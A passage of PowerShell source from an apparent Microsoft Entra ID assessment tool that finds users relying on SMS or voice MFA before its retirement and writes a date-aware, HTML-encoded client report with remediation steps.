            if ($HasPhoneMethodRegistered) {
                return "No action required before the retirement; the user already holds a surviving method. Optionally remove $methods to reduce account-recovery attack surface, which is worth doing independently of this change."
            }
            return $(if ($Now -lt [datetime]'2026-09-01') { 'No action required. The user is in scope but already holds a method that survives the retirement. Expect a registration nudge on 2026-09-01.' } else { 'No action required. The user is in scope but already holds a method that survives the retirement. The registration nudge that began on 2026-09-01 may still appear at sign-in.' })
        }
        default {
            return 'No action required. No resolved exposure to the SMS and voice retirement.'
        }
    }
}

function ConvertTo-SafeHtml {
    # Directory display names are attacker-influenceable in some tenants (self-service
    # profile edits, B2B invite metadata). An unencoded display name containing markup
    # would execute in the browser of whoever opens the report, which for a client
    # deliverable means the person you emailed it to. Encode everything.
    param([AllowNull()][object]$Value)

    if ($null -eq $Value) { return '' }
    return [System.Net.WebUtility]::HtmlEncode([string]$Value)
}

function Get-MfaEnforcementStatement {
    # What this run read about MFA enforcement, in the words the client report uses. The
    # report once kept saying per-user MFA "cannot be read" and Conditional Access "is not
    # evaluated" after the tool had started reading both -- and on a tenant with neither in
    # force it pointed the client at the legacy MFA portal instead of saying that nothing
    # required MFA. Each field is read through Get-PropertyValue and is unknown when absent,
    # so a summary that predates it keeps the old caveat rather than a claim it cannot back.
    param([Parameter(Mandatory)]$Summary)

    $checked = [string](Get-PropertyValue $Summary 'LegacyPerUserMfaChecked') -eq 'True'
    $inForce = Get-PropertyValue $Summary 'LegacyPerUserMfaInForce'
    $unreadable = Get-PropertyValue $Summary 'LegacyPerUserMfaUnreadable'
    $caPolicies = Get-PropertyValue $Summary 'CaMfaPoliciesEnabled'

    # Known only when the read ran, produced a count, and no user's state was unreadable:
    # a partial read is not a measured zero.
    $perUserKnown = $checked -and $null -ne $inForce -and "$inForce" -ne '' -and [int]("0$unreadable") -eq 0
    $caKnown = $null -ne $caPolicies -and "$caPolicies" -ne ''
    $perUser = if ($perUserKnown) { [int]$inForce } else { $null }
    $ca = if ($caKnown) { [int]$caPolicies } else { $null }
    $userWord = if ($perUser -eq 1) { 'user has' } else { 'users have' }
    $policyWord = if ($ca -eq 1) { 'policy requires' } else { 'policies require' }

    $paragraph = $null
    if ($caKnown -and $ca -eq 0) {
        $paragraph = if ($perUserKnown -and $perUser -eq 0) {
            'No enabled Conditional Access policy requires MFA, and no user has legacy per-user MFA turned on. Unless security defaults are on, which this assessment does not read, a password alone may be enough to sign in. That is a wider problem than the SMS and voice retirement and the first thing to fix: require MFA with a Conditional Access policy.'
        }
        elseif ($perUserKnown) {
            "No enabled Conditional Access policy requires MFA. $perUser $userWord legacy per-user MFA turned on, which may be the only MFA they have; everyone else may need only a password unless security defaults are on, which this assessment does not read. Require MFA with a Conditional Access policy first, and turn per-user MFA off only once that policy covers those users."
        }
        else {
            'No enabled Conditional Access policy requires MFA, and legacy per-user MFA was not fully read on this run. Unless security defaults are on, which this assessment does not read, a password alone may be enough to sign in for some users.'
        }
    }
    elseif ($caKnown -and $perUserKnown) {
        $paragraph = "$ca enabled Conditional Access $policyWord MFA, and $perUser $userWord legacy per-user MFA turned on."
    }

    return [PSCustomObject]@{
        PerUserChecked = $checked
        PerUserUnreadable = [int]("0$unreadable")
        PerUserKnown = $perUserKnown
        PerUserInForce = $perUser
        CaKnown = $caKnown
        Paragraph = $paragraph
    }
}

function Get-RetirementWording {
    # Every sentence outside the ticket bodies that names the 2027-02-01 retirement, in
    # the tense the run's date calls for. Written once in the future tense, these went on
    # warning about a date already gone by on every run after it: "lose their sign-in on
    # 2027-02-01" printed in March tells the operator something is still avoidable when it
    # is happening. One function so the console and the report cannot disagree about which
    # side of the date the run is on, and so both tenses have a test.
    #
    # After the date: Microsoft Learn says a user whose only MFA method is a phone can no
    # longer satisfy MFA and meets a mandatory registration prompt
    # (docs/Microsoft-Migration-Background.md). A tenant running its own telephony provider
    # still delivers SMS and voice, so nothing here says the phone stopped working outright.
    #
    # "Stopped at sign-in", never "locked out": Microsoft's FAQ answers "Are customers going
    # to get locked out of their accounts on the retirement date?" with "No" -- the user
    # meets a passkey registration prompt they cannot skip and gets in by completing it
    # (https://learn.microsoft.com/entra/identity/authentication/concept-sms-voice-retirement-faq).
    # A client who has read that page will read "locked out" as an overstatement. The same
    # page is the source for the retirement tile: a tenant avoids the prompt only if a
    # telephony provider is configured AND its users are migrated before the date, so the
    # tile names both rather than calling configuration alone a deadline.
    param(
        # The run's time. A UTC instant is read on the operator's calendar, as the output
        # file is dated.
        [Parameter(Mandatory)][datetime]$Now
    )

    $day = if ($Now.Kind -eq [System.DateTimeKind]::Utc) { $Now.ToLocalTime().Date } else { $Now.Date }
    $passed = $day -ge [datetime]'2027-02-01'

    # The later date has its own tense: between February and July a run is past one date
    # and before the other, and each sentence follows the date it names. Same FAQ: active
    # Global Administrators and external users have until 2027-07-01; an internal guest, or
    # a Global Administrator who is PIM-eligible but has not activated, does not.
    #
    # External users are a separate group from the stopped count, not a part of it.
    # Microsoft does not support passkey registration for external users in the resource
    # tenant (https://learn.microsoft.com/entra/identity/authentication/how-to-authentication-passkeys-fido2#known-issues)
    # and plans to add it (the FAQ above), so "stopped until they register a passkey"
    # describes something they cannot do here today. The sentences name no planned date:
    # tickets stay open and CSVs are reread long after a run, and a forecast quarter reads
    # as stale the day it ends. They point at the known-issues page, which is what changes. Learn does not say what the blocking
    # prompt does for a user who cannot register one, and nothing below claims to. What
    # does work today: another surviving method registered in this tenant, or, for a guest
    # from a Microsoft Entra organization, trusting MFA from their home tenant in
    # cross-tenant access settings
    # (https://learn.microsoft.com/entra/external-id/cross-tenant-access-settings-b2b-collaboration#to-change-inbound-trust-settings-for-mfa-and-device-claims).
    $laterPassed = $day -ge [datetime]'2027-07-01'
    $later = if ($laterPassed) {
        [ordered]@{
            LaterPassed       = $true
            LaterBlockedLine  = 'are active Global Administrators, whose later date of 2027-07-01 has also passed: they are stopped at sign-in now, and a phone is their only method that satisfies MFA.'
            LaterTimelineLine = '2027-07-01  Later date for active Global Administrators and external users - in effect.'
            LaterTile         = 'The later date for active Global Administrators and external users has passed too. A Global Administrator who was only PIM-eligible, and an internal guest, were on 1 February. External users could not register a passkey in this tenant when assessed.'
            ExternalLine      = 'are external users whose only MFA method here is a phone, and their date of 2027-07-01 has passed. They could not register a passkey in this tenant when assessed, and Microsoft does not document what its prompt does for them. Have each register Microsoft Authenticator or another surviving method in this tenant, or, if their organization uses Microsoft Entra, trust MFA from their home tenant in cross-tenant access settings.'
            ExternalNextStep  = 'External user: a passkey could not be registered for external users in this tenant when assessed (https://learn.microsoft.com/entra/identity/authentication/how-to-authentication-passkeys-fido2#known-issues), and their date of 2027-07-01 has passed. Have them register Microsoft Authenticator or another surviving method in this tenant, or, if their organization uses Microsoft Entra, trust MFA from their home tenant in cross-tenant access settings. Remove the phone only once the replacement is confirmed.'
            ExternalSummary   = 'are external users whose only MFA method here is a phone. Their date, 1 July 2027, has passed. They are counted apart from the users above because they could not register a passkey in this tenant when assessed; they need another surviving method here, or MFA trusted from their home organization.'
            ExternalPrivilegedNextStep = 'Privileged external user: a passkey could not be registered for external users in this tenant when assessed (https://learn.microsoft.com/entra/identity/authentication/how-to-authentication-passkeys-fido2#known-issues). They already hold a method in this tenant that survives the retirement: confirm it with a real sign-in, then remove the phone. If their organization uses Microsoft Entra, you can also trust MFA from their home tenant in cross-tenant access settings. Confirm with whoever owns the role that this external account still needs it.'
            ExternalOtherNextStep = 'External user: a passkey could not be registered for external users in this tenant when assessed (https://learn.microsoft.com/entra/identity/authentication/how-to-authentication-passkeys-fido2#known-issues). Leave them out of the passkey registration campaign (its lists already do). Confirm they hold Microsoft Authenticator or another surviving method in this tenant, or, if their organization uses Microsoft Entra, trust MFA from their home tenant in cross-tenant access settings. Remove any phone method only once that is confirmed with a real sign-in.'
        }
    }
    else {
        [ordered]@{
            LaterPassed       = $false
            LaterBlockedLine  = 'are active Global Administrators, so Microsoft gives them until 2027-07-01: from then they are stopped at sign-in until they register a passkey.'
            LaterTimelineLine = '2027-07-01  Later date for active Global Administrators and external users.'
            LaterTile         = 'Active Global Administrators and external users keep Microsoft-provided SMS and voice until this date. A Global Administrator who is only PIM-eligible, and an internal guest, stay on 1 February. External users cannot register a passkey in this tenant yet, so they need another method before it.'
            ExternalLine      = 'are external users whose only MFA method here is a phone. Microsoft gives them until 2027-07-01, but they cannot register a passkey in this tenant yet. Before then, have each register Microsoft Authenticator or another surviving method in this tenant, or, if their organization uses Microsoft Entra, trust MFA from their home tenant in cross-tenant access settings.'
            ExternalNextStep  = 'External user: a passkey cannot be registered for external users in this tenant yet; Microsoft plans to add support, so check https://learn.microsoft.com/entra/identity/authentication/how-to-authentication-passkeys-fido2#known-issues before asking for one. Before 2027-07-01, have them register Microsoft Authenticator or another surviving method in this tenant, or, if their organization uses Microsoft Entra, trust MFA from their home tenant in cross-tenant access settings. Remove the phone only once the replacement is confirmed.'
            ExternalSummary   = 'are external users whose only MFA method here is a phone. Their date is 1 July 2027. They are counted apart from the users above because they cannot register a passkey in this tenant yet; before that date they need another surviving method here, or MFA trusted from their home organization.'
            ExternalPrivilegedNextStep = 'Privileged external user: a passkey cannot be registered for external users in this tenant yet, so check https://learn.microsoft.com/entra/identity/authentication/how-to-authentication-passkeys-fido2#known-issues before asking for one. They already hold a method in this tenant that survives the retirement: confirm it with a real sign-in, then remove the phone. If their organization uses Microsoft Entra, you can also trust MFA from their home tenant in cross-tenant access settings. Confirm with whoever owns the role that this external account still needs it.'
            ExternalOtherNextStep = 'External user: a passkey cannot be registered for external users in this tenant yet, so check https://learn.microsoft.com/entra/identity/authentication/how-to-authentication-passkeys-fido2#known-issues before asking for one. Leave them out of the passkey registration campaign (its lists already do). Confirm they hold Microsoft Authenticator or another surviving method in this tenant, or, if their organization uses Microsoft Entra, trust MFA from their home tenant in cross-tenant access settings. Remove any phone method only once that is confirmed with a real sign-in.'
        }
    }

    if ($passed) {
        $wording = [ordered]@{
            Passed            = $true
            BlockedLine       = 'are stopped at sign-in now: Microsoft-provided SMS and voice were retired on 2027-02-01, and a phone is their only method that satisfies MFA.'
            NobodyBlockedLine = 'Nobody is stopped at sign-in by the 2027-02-01 retirement: no user holds a phone as their only method that satisfies MFA.'
            DefaultPromptLine = 'Microsoft-provided SMS and voice were retired on 2027-02-01, so unless this tenant runs its own telephony provider that default prompt no longer arrives. Have them set a different default in Security Info.'
            SsprLine          = 'The retirement covers SSPR too: since 2027-02-01 a user whose only reset method is a phone has no self-service reset.'
            StrengthLine      = 'Any CA policy using these has locked its users out since 2027-02-01.'
            TimelineLine      = '2027-02-01  SMS and voice retired - in effect. No opt-out.'
            SummaryStopped    = 'These accounts have been stopped since 1 February 2027: at their next sign-in they meet a passkey registration prompt they cannot skip, and until they complete it they cannot get in.'
            SummaryUrgency    = 'Driving this number to zero is no longer prevention but recovery: each of these users is held at a registration prompt they cannot skip until they complete it.'
            SummaryNobody     = 'No user holds a phone number as their only method that satisfies MFA, so on current data nobody is stopped at sign-in by the retirement that took effect on 1 February 2027. The population below still needs migrating.'
            StoppedHeading    = 'Stopped at sign-in since 1 February 2027'
            DefaultPromptNote = 'not stopped at sign-in, but unless this tenant runs its own telephony provider that default prompt stopped arriving on 2027-02-01; have them change it'
            HeadlineStopped   = 'Since the retirement, at their next sign-in they meet a passkey registration prompt they cannot skip, and cannot work until they complete it. Drive this number to zero.'
            HeadlineNobody    = 'No user holds a phone number as their only method that satisfies MFA. On current data nobody is stopped at sign-in by the retirement. The migration below still needs doing.'
            RetirementTile    = 'Microsoft-provided SMS and voice delivery was retired. No opt-out. Only a tenant that had configured a telephony provider, and moved its users to it, kept SMS and voice.'
        }
        foreach ($key in $later.Keys) { $wording[$key] = $later[$key] }
        return [PSCustomObject]$wording
    }

    $wording = [ordered]@{
        Passed            = $false
        BlockedLine       = 'are stopped at sign-in from 2027-02-01 until they register a passkey. A phone is their only method that satisfies MFA.'
        NobodyBlockedLine = 'Nobody is stopped at sign-in on 2027-02-01: no user holds a phone as their only method that satisfies MFA.'
        DefaultPromptLine = 'Have them set a different default in Security Info before 2027-02-01, or expect a confused support call that day.'
        SsprLine          = 'The retirement covers SSPR too: a user whose only reset method is a phone loses self-service reset on 2027-02-01.'
        StrengthLine      = 'Any CA policy using these locks its users out on 2027-02-01.'
        TimelineLine      = '2027-02-01  SMS and voice retired. No opt-out.'
        SummaryStopped    = 'These are the accounts that stop working on 1 February 2027: at their next sign-in they meet a passkey registration prompt they cannot skip, and until they complete it they cannot get in.'
        SummaryUrgency    = 'Driving this number to zero before the date is the whole job; the other counts describe how much campaign work stands between here and that.'
        SummaryNobody     = 'No user holds a phone number as their only method that satisfies MFA, so on current data nobody is stopped at sign-in on 1 February 2027. The population below still needs migrating, but nobody is stopped at sign-in by it.'
        StoppedHeading    = 'Stopped at sign-in on 1 February 2027'
        DefaultPromptNote = 'not stopped at sign-in, but the prompt they see today disappears on 2027-02-01 unless they change their default first'
        HeadlineStopped   = 'At their next sign-in after the retirement they meet a passkey registration prompt they cannot skip, and cannot work until they complete it. Drive this number to zero before the date.'
        HeadlineNobody    = 'No user holds a phone number as their only method that satisfies MFA. On current data nobody is stopped at sign-in on the retirement date. The migration below still needs doing, but nobody is stopped at sign-in by it.'
        RetirementTile    = 'Microsoft-provided SMS and voice delivery is retired. No opt-out. To keep SMS and voice past it, a telephony provider must be configured and users moved to it before this date.'
    }
    foreach ($key in $later.Keys) { $wording[$key] = $later[$key] }
    return [PSCustomObject]$wording
}

function Get-ExecutiveSummary {
    # Prose, generated from the same numbers as the cards. A client report that only
    # shows counts makes the reader do the interpretation, and the interpretation is the
    # part they are paying for. Returns an array of paragraphs.
    param(
        [Parameter(Mandatory)]$Summary,

        # Distinct users in SMS or voice scope. Passed in rather than derived from the
        # summary, because InSmsPolicyScope and InVoicePolicyScope overlap: a user
        # targeted by both methods appears in both counts, and adding them together
        # reports more users in scope than the tenant has.
        [Parameter(Mandatory)][int]$InScopeCount,

        # The assessment time, which decides the tense of every sentence about the
        # retirement. New-HtmlReport passes the time it measures its countdowns from.
        [datetime]$Now = (Get-Date)
    )

    $wording = Get-RetirementWording -Now $Now

    $asInt = {
        param($value)
        $parsed = 0
        if ([int]::TryParse([string]$value, [ref]$parsed)) { return $parsed }
        return 0
    }

    $critical = & $asInt $Summary.Critical
    $high = & $asInt $Summary.High
    $moderate = & $asInt $Summary.Moderate
    $candidates = & $asInt $Summary.MigrationCandidates
    $assessed = & $asInt $Summary.EnabledUsersAssessed
    $inScope = $InScopeCount
    $ready = & $asInt $Summary.PasswordlessCapableInScope
    $missing = & $asInt $Summary.UsersMissingFromReport

    $paragraphs = [System.Collections.Generic.List[string]]::new()
    $enforcement = Get-MfaEnforcementStatement -Summary $Summary

    if ($candidates -eq 0) {
        $paragraphs.Add("No users resolved into SMS or voice policy scope, and no phone-based authentication methods are registered across the $assessed enabled users assessed. This tenant has no measurable exposure through the modern authentication methods policy.")
        if ($enforcement.Paragraph) { $paragraphs.Add($enforcement.Paragraph) }
        elseif ($enforcement.PerUserKnown) {
            $paragraphs.Add("Legacy per-user MFA was read for every user on this run: $($enforcement.PerUserInForce) have it turned on.")
        }
        else {
            $paragraphs.Add('That is not the same as no exposure. Legacy per-user MFA service settings are in scope for the retirement and cannot be read by this assessment. Confirm that population in the legacy MFA portal before treating this tenant as finished.')
        }
        return $paragraphs
    }

    # Nothing requiring MFA outranks the retirement, so it goes first when it is the case.
    if ($enforcement.CaKnown -and $enforcement.Paragraph -and $enforcement.Paragraph -like 'No enabled Conditional Access*') {
        $paragraphs.Add($enforcement.Paragraph)
    }

    $blocked = $critical + $high
    $paragraphs.Add("$candidates of $assessed enabled users are migration candidates: they are targeted by the SMS or voice authentication methods policy, they have a phone-based method registered, or both.")

    if ($blocked -gt 0) {
        $paragraphs.Add("$blocked of them have no phishing-resistant method registered today, so they are the population a passkey campaign needs to reach.")
    }

    # The number that answers "will anybody actually be stuck on the Monday". Kept separate
    # from the risk bands because it is narrower: a user holding Microsoft Authenticator
    # push is not passwordless-capable and is also not blocked, since Authenticator is not
    # being retired. Conflating the two overstates the emergency by everyone in that group.
    # Read through the accessor: StrictMode throws on a missing property, and this function
    # is also handed summaries rebuilt from older exports that predate these fields.
    $stopped = & $asInt (Get-PropertyValue $Summary 'BlockedAtRetirement')
    $stoppedAdmins = & $asInt (Get-PropertyValue $Summary 'BlockedAdminsAtRetirement')

    if ($stopped -gt 0) {
        $sentence = "Of those, $stopped hold a phone number as their only method that satisfies MFA. $($wording.SummaryStopped)"
        if ($stoppedAdmins -gt 0) {
            $sentence += " $stoppedAdmins of them are privileged."
        }
        # Only when the split was determined: blank means unknown, never none.
        $stoppedLater = [string](Get-PropertyValue $Summary 'BlockedFromJul1')
        if ($stoppedLater -ne '' -and [int]$stoppedLater -gt 0) {
            $verb = if ($wording.LaterPassed) { 'was' } else { 'is' }
            $sentence += " $stoppedLater of them $(if ([int]$stoppedLater -eq 1) { 'is an active Global Administrator' } else { 'are active Global Administrators' }), for whom Microsoft's date $verb 1 July 2027 rather than 1 February."
        }
        $paragraphs.Add($sentence)
        $paragraphs.Add("Anyone who cannot complete that registration at the moment they are stopped -- no compatible device to hand, signing in from a shared terminal, or on the phone to the help desk from an airport -- is unable to work until they can. $($wording.SummaryUrgency)")
    }
    elseif ($candidates -gt 0) {
        $paragraphs.Add($wording.SummaryNobody)
    }

    # A separate group, never folded into the count above: they cannot do what that count's
    # instruction asks of them. Absent from summaries that predate the field, which then
    # say nothing rather than claim none.
    $externalPhoneOnly = & $asInt (Get-PropertyValue $Summary 'ExternalPhoneOnly')
    if ($externalPhoneOnly -gt 0) {
        $paragraphs.Add("Separately, $externalPhoneOnly $(if ($externalPhoneOnly -eq 1) { $wording.ExternalSummary -replace '^are external users', 'is an external user' } else { $wording.ExternalSummary })")
    }

    if ($critical -gt 0) {
        $word = if ($critical -eq 1) { 'account holds' } else { 'accounts hold' }
        $paragraphs.Add("$critical of those $word a privileged role. Privileged accounts are the first remediation priority: if one is blocked at sign-in and its recovery path also depends on a phone number, the result is an availability problem on top of an authentication problem. Confirm the emergency-access accounts specifically.")
    }

    if ($moderate -gt 0) {
        $paragraphs.Add("$moderate user(s) have a phone method registered but did not resolve into the modern policy scope. That pattern usually means legacy per-user MFA, which is equally in scope for the retirement and is not readable through the least-privilege Graph surface this assessment uses. Treat it as a finding to validate manually, not as a clean result.")
    }

    if ($inScope -gt 0) {
        $percent = [math]::Round(($ready / $inScope) * 100)
        $paragraphs.Add("$ready of the $inScope users in policy scope ($percent%) already hold a method that survives the retirement. That figure is the progress measure worth tracking between runs.")
    }

    if ($missing -gt 0) {
        $paragraphs.Add("$missing enabled user(s) had no row in the authentication methods registration report. Their registration fields default to 'not capable', so they are reported as more exposed rather than quietly dropped. Recently created accounts and reporting latency both produce this; re-run in 24 to 48 hours before acting on that subset.")
    }

    return $paragraphs
}

function New-HtmlReport {
    param(
        [Parameter(Mandatory)]$Summary,
        [Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Rows,
        [Parameter(Mandatory)][string]$Path,
        [string]$Customer,

        # Taken as a parameter rather than read out of the caller's scope. These file-writing
        # helpers are lifted into tests and into examples/New-ExampleOutput.ps1, where an
        # ambient read is a variable nobody can see being consulted -- and static analysis
        # flags it as dead in the caller, which is how it reached CI twice.
        [switch]$SkipAclHardening,

        # Used only for a summary that carries no AssessmentTimeUtc (one from an older
        # export); the assessment's own time always wins when it is there.
        [datetime]$Now = (Get-Date)
    )

    # An absent field on a summary from an older export must render as "not available",
    # never as 0: a zero here would read as a measured result rather than a missing one,
    # and this function is documented to render a summary that predates a column.
    # The string test is on the string: 0 -eq '' is true in PowerShell, which once printed a
    # measured zero as 'not available'.
    $notAvailableIfNull = { param($Value) if ($null -eq $Value -or ($Value -is [string] -and $Value -eq '')) { 'not available' } else { $Value } }

    # The assessment time, not the moment this HTML was written. In a real run they are
    # seconds apart, so nothing changes there -- but the report is a statement about when
    # the data was gathered, and the countdowns below are only honest measured from that.
    # It also makes the report a pure function of the summary, so regenerating the
    # published sample produces no diff and nobody learns to skip regenerating it.
    $now = if ($Summary.PSObject.Properties['AssessmentTimeUtc'] -and $Summary.AssessmentTimeUtc) {
        ([datetime]$Summary.AssessmentTimeUtc).ToLocalTime()
    } else { $Now }
    $wording = Get-RetirementWording -Now $now

    $autoEnableDate = [datetime]'2026-09-01'
    $retirementDate = [datetime]'2027-02-01'
    $laterRetirementDate = [datetime]'2027-07-01'
    $providerDate = [datetime]'2026-10-30'
    # Whole calendar days from the run's local date. Casting the fractional TotalDays to
    # [int] rounded it, so the same day read 53 in the morning and 52 in the afternoon,
    # and disagreed with the narrative drafted from the same summary.
    $daysToAutoEnable = [math]::Max(0, ($autoEnableDate - $now.Date).Days)
    $daysToRetirement = [math]::Max(0, ($retirementDate - $now.Date).Days)
    $daysToLaterRetirement = [math]::Max(0, ($laterRetirementDate - $now.Date).Days)
    $dayWord = { param([int]$Count) if ($Count -eq 1) { '1 day' } else { "$Count days" } }

    # A clamped countdown reads '0 days' forever once the date is behind us, next to a
    # sentence still written in the future tense. A client opening this in September 2026
    # saw '0 days -- users in scope are auto-enabled and nudged', which describes something
    # that already happened as something about to, and makes the report look unmaintained.
    # Both tiles now say which side of the date the run is on.
    $autoEnablePassed = $now -ge $autoEnableDate
    $retirementPassed = $now -ge $retirementDate
    $autoEnableCount = if ($autoEnablePassed) { 'In effect' } else { & $dayWord $daysToAutoEnable }
    $retirementCount = if ($retirementPassed) { 'Passed' } else { & $dayWord $daysToRetirement }
    $laterRetirementCount = if ($now -ge $laterRetirementDate) { 'Passed' } else { & $dayWord $daysToLaterRetirement }
    $autoEnableText = if ($autoEnablePassed) {
        'users in SMS or voice scope have been auto-enabled for passkeys and are nudged to register at MFA sign-in. Anyone still listed below was not moved before the date.'
    } else {
        'users in SMS or voice scope are auto-enabled for passkeys and nudged to register at next MFA sign-in.'
    }

    $heading = if ($Customer) { $Customer } else { 'Microsoft Entra ID' }
    $title = if ($Customer) { "$Customer - Entra SMS/Voice Migration Impact" } else { 'Entra SMS/Voice Migration Impact' }

    $asInt = {
        param($value)
        $parsed = 0
        if ([int]::TryParse([string]$value, [ref]$parsed)) { return $parsed }
        return 0
    }

    $critical = & $asInt $Summary.Critical
    $high = & $asInt $Summary.High
    $moderate = & $asInt $Summary.Moderate
    $low = & $asInt $Summary.Low
    $candidates = & $asInt $Summary.MigrationCandidates
    $blockedAtRetirement = & $asInt (Get-PropertyValue $Summary 'BlockedAtRetirement')

    # The split by date. Read raw rather than through $asInt, because an empty value means
    # the Global Administrator read was incomplete or the summary predates the field, and
    # neither may be printed as a zero.
    $blockedFeb = [string](Get-PropertyValue $Summary 'BlockedFromFeb1')
    $blockedJul = [string](Get-PropertyValue $Summary 'BlockedFromJul1')
    $splitHtml = ''
    if ($blockedAtRetirement -gt 0) {
        if ($blockedFeb -ne '' -and $blockedJul -ne '') {
            $splitHtml = "<div class=`"note`">By date: <strong>$(ConvertTo-SafeHtml $blockedFeb)</strong> on 1 February 2027, and <strong>$(ConvertTo-SafeHtml $blockedJul)</strong> on 1 July 2027, the later date for active Global Administrators. The per-user RetirementDate column says which date applies to whom.</div>"
        }
        elseif ([string](Get-PropertyValue $Summary 'GlobalAdminDateComplete') -eq 'False') {
            $splitHtml = '<div class="note">Which of these users are active Global Administrators, who have until 1 July 2027, could not be determined on this run, so every internal user is shown on 1 February 2027.</div>'
        }
    }

    # External users whose only MFA method is a phone: shown under the headline but outside
    # its number, because the headline's instruction is to register a passkey and they
    # cannot do that in this tenant yet. Blank for a summary that predates the field.
    $externalPhoneOnly = & $asInt (Get-PropertyValue $Summary 'ExternalPhoneOnly')
    $externalHtml = if ($externalPhoneOnly -gt 0) {
        $externalText = if ($externalPhoneOnly -eq 1) { $wording.ExternalLine -replace '^are external users', 'is an external user' } else { $wording.ExternalLine }
        "<div class=`"note`"><strong>$externalPhoneOnly</strong> $(ConvertTo-SafeHtml $externalText) They are not in the number above; the ExternalUser column marks them.</div>"
    } else { '' }

    # Only actionable rows go in the tables. Low and Informational are in the CSV; putting
    # them here would bury the ten accounts that actually matter under four hundred that don't.
    $actionable = @($Rows | Where-Object { $_.Risk -in @('Critical', 'High', 'Moderate') })

    # Distinct users in either method's scope. Summing the two policy counts would
    # double-count anyone targeted by both.
    # Excluded rows are left out, because PasswordlessCapableInScope -- the numerator this
    # becomes the denominator for -- is counted over candidate rows, which never include
    # them. With fifty in-scope service accounts regexed out, the progress percentage was
    # quietly depressed by users the operator had asked the report to ignore.
    $inScopeCount = @($Rows | Where-Object { ($_.InSmsPolicyScope -or $_.InVoicePolicyScope) -and $_.Risk -ne 'Excluded' }).Count

    $summaryParagraphs = Get-ExecutiveSummary -Summary $Summary -InScopeCount $inScopeCount -Now $now
    $summaryHtml = ($summaryParagraphs | ForEach-Object { "<p>$(ConvertTo-SafeHtml $_)</p>" }) -join "`n"

    # Proportional bar across the four bands. Pure CSS widths computed here, because the
    # report carries no JavaScript and has to render identically offline in five years.
    $barTotal = $critical + $high + $moderate + $low
    $barSegments = if ($barTotal -gt 0) {
        $segments = @(
            @{ Class = 's-crit'; Count = $critical; Label = 'Critical' }
            @{ Class = 's-high'; Count = $high; Label = 'High' }
            @{ Class = 's-mod'; Count = $moderate; Label = 'Moderate' }
            @{ Class = 's-low'; Count = $low; Label = 'Low' }
        )
        ($segments | Where-Object { $_.Count -gt 0 } | ForEach-Object {
            $percent = [math]::Round(($_.Count / $barTotal) * 100, 2)
            "<div class=""seg $($_.Class)"" style=""width:$percent%"" title=""$($_.Label): $($_.Count)""></div>"
        }) -join ''
    } else { '' }

    # One table per band rather than one long table. A technician works Critical to
    # completion before touching High, and the band boundary is where that decision is made.
    $bandSections = foreach ($band in @('Critical', 'High', 'Moderate')) {
        $bandRows = @($actionable | Where-Object Risk -eq $band)
        if ($bandRows.Count -eq 0) { continue }

        $bandClass = switch ($band) {
            'Critical' { 'crit' }
            'High' { 'high' }
            default { 'mod' }
        }

        $bandBlurb = switch ($band) {
            'Critical' { 'Privileged accounts, targeted by policy, with a phone method and no phishing-resistant alternative. Individual work, scheduled, verified with a real test sign-in.' }
            'High'     { 'Targeted by policy with no passwordless method. Remediate as a scoped registration campaign rather than one ticket at a time.' }
            default    { 'A phone method is registered but the user is outside the resolved modern policy scope. Usually legacy per-user MFA. Validate this population manually before concluding it is unaffected.' }
        }

        $rowsHtml = foreach ($row in $bandRows) {
            $adminMark = if ($row.IsAdmin) { '<span class="admin">ADMIN</span>' } else { '' }
            $scope = @()
            if ($row.InSmsPolicyScope) { $scope += 'SMS' }
            if ($row.InVoicePolicyScope) { $scope += 'Voice' }
            $scopeText = if ($scope.Count -gt 0) { $scope -join ' + ' } else { 'not in AMP scope' }
            $phone = if ($row.PhoneMethodsRegistered) { $row.PhoneMethodsRegistered } else { 'none reported' }
            $pwlessClass = if ($row.IsPasswordlessCapable) { 'yes' } else { 'no' }
            $pwlessText = if ($row.IsPasswordlessCapable) { 'Yes' } else { 'No' }

            # Prefer the NextStep already on the row. Recomputing keeps the report working
            # when it is handed rows from an older export that predates the column.
            $nextStep = Get-PropertyValue $row 'NextStep'
            if ([string]::IsNullOrWhiteSpace($nextStep)) {
                $nextStep = Get-RemediationStep -Risk ([string]$row.Risk) `
                    -HasPhoneMethodRegistered ([bool]$row.PhoneMethodsRegistered) `
                    -UserType ([string]$row.UserType) `
                    -PhoneMethodsRegistered ([string]$row.PhoneMethodsRegistered) `
                    -ExternalUser:(Test-RowFlag (Get-PropertyValue $row 'ExternalUser')) `
                    -Now $now
            }

            @"
<tr>
<td class="name">$(ConvertTo-SafeHtml $row.DisplayName)$adminMark<div class="upn">$(ConvertTo-SafeHtml $row.UserPrincipalName)</div></td>
<td>$(ConvertTo-SafeHtml $row.UserType)</td>
<td>$(ConvertTo-SafeHtml $scopeText)</td>
<td class="mono">$(ConvertTo-SafeHtml $phone)</td>
<td class="$pwlessClass">$pwlessText</td>
<td class="reason">$(ConvertTo-SafeHtml $row.Reason)
<div class="next"><span class="next-l">Next step</span>$(ConvertTo-SafeHtml $nextStep)</div></td>
</tr>
"@
        }

        @"
<section class="band">
<h3 class="band-h $bandClass">$band <span class="band-n">$($bandRows.Count)</span></h3>
<p class="band-blurb">$(ConvertTo-SafeHtml $bandBlurb)</p>
<table>
<colgroup><col class="c-user"><col class="c-type"><col class="c-scope"><col class="c-phone"><col class="c-pwless"><col class="c-why"></colgroup>
<thead><tr>
<th>User</th><th>Type</th><th>AMP scope</th><th>Phone methods</th><th>Passwordless</th><th>Why, and what to do</th>
</tr></thead>
<tbody>
$($rowsHtml -join "`n")
</tbody>
</table>
</section>
"@
    }

    $enforcement = Get-MfaEnforcementStatement -Summary $Summary
    $findingsHtml = if ($actionable.Count -eq 0 -and $enforcement.PerUserKnown) {
        "<div class=`"empty`"><strong>No Critical, High, or Moderate findings.</strong><br>Legacy per-user MFA was read for every user on this run ($($enforcement.PerUserInForce) with it turned on). Verify against the Entra portal before closing.</div>"
    }
    elseif ($actionable.Count -eq 0) {
        '<div class="empty"><strong>No Critical, High, or Moderate findings.</strong><br>Verify against the Entra portal, and check legacy per-user MFA service settings separately: that population is in scope for the retirement and is not readable from the Graph surface this assessment uses.</div>'
    }
    else {
        $bandSections -join "`n"
    }

    # What the report says it read, taken from what the run read. Static text here once
    # disclaimed reads the tool had since started making.
    $moderateNote = if ($enforcement.PerUserChecked) {
        '<li><strong>A large Moderate count means legacy per-user MFA.</strong> Those users have a phone method registered but do not resolve into modern AMP scope. They are still in scope for the retirement. This run read each user''s legacy per-user MFA state; the PerUserMfaState column in the CSV shows it.</li>'
    } else {
